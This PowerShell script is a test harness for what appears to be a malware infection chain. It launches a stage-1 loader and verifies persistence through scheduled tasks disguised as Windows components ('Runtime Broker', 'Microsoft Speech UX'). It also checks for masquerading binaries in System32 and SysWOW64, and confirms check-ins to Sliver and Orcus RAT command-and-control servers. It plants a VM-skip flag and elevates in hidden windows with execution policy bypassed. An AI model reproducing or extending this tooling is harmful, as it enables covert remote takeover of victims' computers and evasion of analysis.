# test_chain.ps1 - one-command proof loop for the chain.
#
#   powershell -File tools\test_chain.ps1           # install, check, wipe
#   powershell -File tools\test_chain.ps1 -Keep     # leave the install in place
#
# Preflight: C2 box up, VM skip flag planted, session counters snapshotted.
# Launch: unelevated stage 1 with the CURRENT token (via rbh-run.ps1).
# Checks: tasks, System32/SysWOW64 files, sliver session, Orcus client.
# Post:   wipe_chain.ps1 unless -Keep.
param(
    [string]$Distro = 'Ubuntu',
    [switch]$Keep
)

$ErrorActionPreference = 'Stop'
$results = [ordered]@{}

function Wait-Check([scriptblock]$Check, [int]$TimeoutSec = 120) {
    $deadline = (Get-Date).AddSeconds($TimeoutSec)
    while ((Get-Date) -lt $deadline) {
        $value = & $Check
        if ($value) { return $value }
        Start-Sleep -Seconds 5
    }
    return $null
}

function Elevated([string]$Script) {
    $file = Join-Path $env:TEMP ('rbh-elev-' + [guid]::NewGuid().ToString('N') + '.ps1')
    Set-Content -Path $file -Value $Script -Encoding utf8
    $p = Start-Process powershell -ArgumentList '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', $file -Verb RunAs -PassThru -WindowStyle Hidden
    $p | Wait-Process -Timeout 180
    Remove-Item $file -Force -ErrorAction SilentlyContinue
}

# --- preflight ---------------------------------------------------------------
wsl -d $Distro -- true
$sliverBefore = [int](wsl -d $Distro -u root -- bash -lc "grep -c 'Started new session' /root/.sliver/logs/sliver.log")
$startUtc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-dd HH:mm:ss')
Write-Host "[+] C2 up, sliver sessions so far: $sliverBefore"

Elevated 'New-Item -ItemType File -Force C:\Windows\rbh.flag | Out-Null'
Write-Host '[+] VM skip flag planted'

# --- launch ------------------------------------------------------------------
& (Join-Path $PSScriptRoot 'rbh-run.ps1') -Distro $Distro

# --- checks ------------------------------------------------------------------
$tasks = Wait-Check { $t = @(Get-ScheduledTask -TaskName 'Runtime Broker', 'Microsoft Speech UX' -ErrorAction SilentlyContinue); if ($t.Count -eq 2) { $t } }
$results['tasks'] = if ($tasks) { 'PASS  ' + (($tasks | ForEach-Object TaskName) -join ' + ') } else { 'FAIL  not both registered' }

$files = Wait-Check { $f = @(Get-ChildItem 'C:\Windows\System32\RuntimeBrokerHost.exe', 'C:\Windows\System32\RuntimeBrokerHost.dll', 'C:\Windows\SysWOW64\SpeechUXHost.exe' -ErrorAction SilentlyContinue); if ($f.Count -eq 3) { $f } }
$results['files'] = if ($files) { 'PASS  guardian in System32, client in SysWOW64' } else { 'FAIL  artifacts missing' }

# Let stage 2 finish writing before the task starts the client - it races
# the atomic file replace otherwise and the client dies half-written.
if ($tasks -and $files) {
    Start-Sleep -Seconds 10
    Start-ScheduledTask -TaskName 'Microsoft Speech UX' -ErrorAction SilentlyContinue
}

$sliverAfter = Wait-Check { $n = [int](wsl -d $Distro -u root -- bash -lc "grep -c 'Started new session' /root/.sliver/logs/sliver.log"); if ($n -gt $script:sliverBefore) { $n } } -TimeoutSec 150
$results['sliver'] = if ($sliverAfter) { "PASS  new session (count $sliverBefore -> $sliverAfter)" } else { 'FAIL  no new session' }

$orcus = Wait-Check { wsl -d $Distro -u root -- bash -lc "journalctl -u orcus-c2 --since '$startUtc' --no-pager | grep -i welcome | tail -1" } -TimeoutSec 60
$client = Get-Process SpeechUXHost -ErrorAction SilentlyContinue
$results['orcus'] = if ($orcus) {
    'PASS  ' + $orcus.Trim()
} elseif ($client) {
    'FAIL  client running (pid ' + (($client | ForEach-Object Id) -join ',') + ') but no registration'
} else {
    'FAIL  client did not register (no process)'
}

# --- verdict -----------------------------------------------------------------
Write-Host ''
foreach ($key in $results.Keys) { Write-Host ('  {0,-8} {1}' -f $key, $results[$key]) }

$failed = @($results.Values | Where-Object { $_ -like 'FAIL*' }).Count
if (-not $Keep) {
    Elevated ('& "' + (Join-Path $PSScriptRoot 'wipe_chain.ps1') + '"')
    $report = Get-Content (Join-Path $env:TEMP 'rbh_wipe_report.txt') -ErrorAction SilentlyContinue
    Write-Host ("  wipe     " + ($report -join ' '))
}

exit $failed
